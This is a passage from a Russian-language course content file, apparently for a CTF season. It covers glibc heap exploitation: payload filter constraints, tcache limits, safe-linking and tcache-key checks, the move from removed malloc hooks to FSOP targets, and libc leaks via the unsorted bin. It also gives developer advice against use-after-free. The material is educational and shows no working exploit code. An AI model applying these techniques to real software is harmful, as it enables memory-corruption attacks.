          '**фильтры**: `\\n`/`\\x00` в адресах, whitespace в scanf("%s"), лимит 7 чанков на бин tcache.',
        ] },
        { type: 'callout', variant: 'info', title: 'Защита со стороны разработчика', text: 'Аллокаторные проверки (safe-linking, key, выравнивание) — смягчение, не решение: класс UAF жив, пока указатель не обнулён. Настоящая защита — на стороне приложения: обнулять слоты/указатели после free (или smart pointers), не шарить один массив объектов между типами, проверять границы каждой записи и считать name-поля не доверяя size. Каждая задача сезона — иллюстрация одного пропущенного обнуления.' },
        {
          type: 'callout',
          variant: 'info',
          title: 'Примечания к главе',
          text: '**проверка выравнивания (2.32+)** — `addr & 0xf == 0` для цели отравления. • **tcache key (2.29+)** — детект double free. • **2.34+** — `__free_hook`/`__malloc_hook` удалены: цели переезжают на FSOP и exit-хендлеры. • **unsorted-лик не шифруется** — libc-лик жив во всех версиях.',
        },
      ],
    },
  ],
};
